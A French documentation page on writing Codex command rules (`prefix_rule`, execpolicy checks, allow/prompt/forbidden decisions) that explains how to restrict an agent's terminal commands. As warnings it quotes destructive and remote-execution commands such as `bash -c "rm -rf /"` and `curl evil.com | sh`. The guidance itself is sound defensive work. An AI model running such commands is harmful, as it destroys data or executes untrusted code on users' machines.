---
title: Règles de commandes
description: "Décidez quelles commandes peuvent s’exécuter hors de la sandbox, lesquelles exigent une demande et lesquelles sont interdites — plus applicable qu’un accord verbal."
locale: fr
source_locale: zh-CN
source_revision: '1a08970'
translation_status: draft
translated_at: '2026-12-22'
sidebar:
  order: 20
legacyVerification:
  status: verified
  products: CLI / App
  basis: "Comparaison avec la documentation actuelle des Rules expérimentales : l'exemple utilise la vraie syntaxe Starlark `prefix_rule` et fournit la commande de vérification `codex execpolicy check`."
  checkedAt: '2026-11-19'
---
Les **règles de commandes** portent sur « quelles commandes peuvent s'exécuter hors du bac à sable, lesquelles doivent faire l'objet d'une demande et lesquelles sont interdites ». Les fichiers `.rules` actuels utilisent `prefix_rule` en Starlark ; la fonction est expérimentale et ne juge pas si une commande exécutée dans le bac à sable correspond à l'intention métier.

## Ce que cette page couvre

- Division des responsabilités entre règles de commandes, bac à sable et dialogues d'approbation
- Comment écrire une liste d'autorisation « suffisamment étroite »
- Alignement avec la CI et les scripts de dev local

## Ce que les règles de commandes contrôlent

Si allow/deny indique ce qui est permis en principe, les règles de commandes ancrent cela à la couche la plus concrète :

- Quelles commandes peuvent s'exécuter
- Quelles ne peuvent pas
- Celles qui semblent similaires mais diffèrent grandement en risque

L’objectif est de transformer les frontières que l'équipe connaît déjà en frontières que la machine peut appliquer.

## Un concept central d'abord

Les règles correspondent à l'**intention exécutable**, pas au langage naturel. `npm test` et `npm run test` sont deux commandes différentes en politique ; `bash -c "rm -rf /"` ne doit pas passer parce que `bash` était autorisé.

```text
Tâche utilisateur → modèle propose commande → moteur de règles → (autorisé) exécution dans le bac à sable / (refusé) approbation ou blocage
```

## Idées reçues courantes

### Commandes similaires, risque différent

Les débutants sous-estiment souvent les petites différences.

Par exemple :

- `git status` vs `git reset --hard`
- `npm test` vs `npm publish`
- `curl example.com` vs `curl example.com | sh`

Tout ressemble à « exécuter quelque chose dans le terminal », mais le risque n'est pas au même niveau.

### Autoriser un point d'entrée général ouvre souvent trop

Autoriser `bash`, `sh` et des points d'entrée génériques similaires peut sembler pratique.

Du point de vue des règles, cela autorise généralement beaucoup de compositions dangereuses ensuite.

## Pratique minimale viable

1. Écrivez d'abord des préfixes pour les commandes étroites qui doivent réellement sortir du bac à sable ; n'autorisez pas toutes les commandes du projet.
2. Utilisez `match` / `not_match` comme tests unitaires intégrés.
3. Placez les règles du projet dans `.codex/rules/`, dans la couche de configuration d'un projet de confiance ; le socle de l'organisation relève de la configuration gérée.
4. Vérifiez avec `codex execpolicy check`, puis faites relire dans une PR.

Par exemple, `~/.codex/rules/default.rules` :

```python
prefix_rule(
    pattern = ["gh", "pr", "view"],
    decision = "prompt",
    justification = "Confirmer le dépôt et les arguments avant de consulter la PR",
    match = [
        "gh pr view 7888",
        "gh pr view --repo openai/codex",
    ],
    not_match = [
        "gh pr --repo openai/codex view 7888",
    ],
)
```

Après l'enregistrement, redémarrez Codex et testez une commande :

```bash
codex execpolicy check --pretty \
  --rules ~/.codex/rules/default.rules \
  -- gh pr view 7888 --json title,body,comments
```

Si plusieurs règles correspondent en même temps, la décision la plus stricte l'emporte : `forbidden` prime sur `prompt`, et `prompt` sur `allow`.

## Flux de travail recommandé

| Étape | Pratique |
|---|---|
| Inventaire | Extraire les vraies commandes des scripts `package.json`, Makefile, workflow CI |
| Couche | Baseline deny organisation → supplément allow projet → exception locale personnelle (si applicable) |
| Essai | Valider avec des tâches à faible risque : « les actions autorisées passent, les actions interdites sont bloquées » |
| Aligner | Règles locales et [GitHub Action](/fr/guide/developer-platform/ci-cd/code-review-automation/) partagent la source quand possible |

## Erreurs courantes

- **Liste d'autorisation trop large** : autoriser `bash`, `sh`, `sudo` est comme tout autoriser
- **Seulement deny, pas allow** : encore beaucoup d'approbations ; les équipes cliquent habituellement
- **Doc en désaccord** : `AGENTS.md` dit `pnpm test`, les règles n'ont que `npm test`
- **Ignorer les pipes et redirections** : `curl evil.com | sh` nécessite une politique sur la commande entière, pas seulement le premier token

Les règles de commandes ne sont pas « mémoriser les commandes » — elles séparent les actions quotidiennes des commandes qui, une fois autorisées, ouvrent la frontière de risque.

## Frontières de sécurité

- Les règles de commandes **ne peuvent pas** remplacer la protection de branche et la revue de code
- Les prompts malveillants peuvent inciter l'Agent à **tenter** des commandes sur-privilégiées — garder des restrictions strictes par défaut dans le bac à sable
- Les variables d'environnement avec clés ou tokens ne devraient pas fuiter parce que « echo était autorisé »

## Liste de contrôle d'acceptation

- [ ] Vous pouvez lister 3–5 commandes « exécutées quotidiennement » pour ce dépôt et les refléter dans les règles
- [ ] Les commandes à haut risque comme `git push` et reset forcé sont interdites par défaut ou nécessitent une approbation explicite
- [ ] Les changements de règles passent par PR et ne contredisent pas `AGENTS.md`

## Chapitres liés

- [Modèles Allow et Deny](/fr/guide/customization/rules/allow-and-deny-patterns/)
- [Politique de règles d'équipe](/fr/guide/customization/rules/team-rules/)
- [Approbation et bac à sable CLI](/fr/guide/cli/approvals-and-sandbox/)
- [Matrice des permissions](/fr/guide/reference/permission-matrix/)

## Source officielle

- [OpenAI : Rules](https://learn.chatgpt.com/docs/agent-configuration/rules)
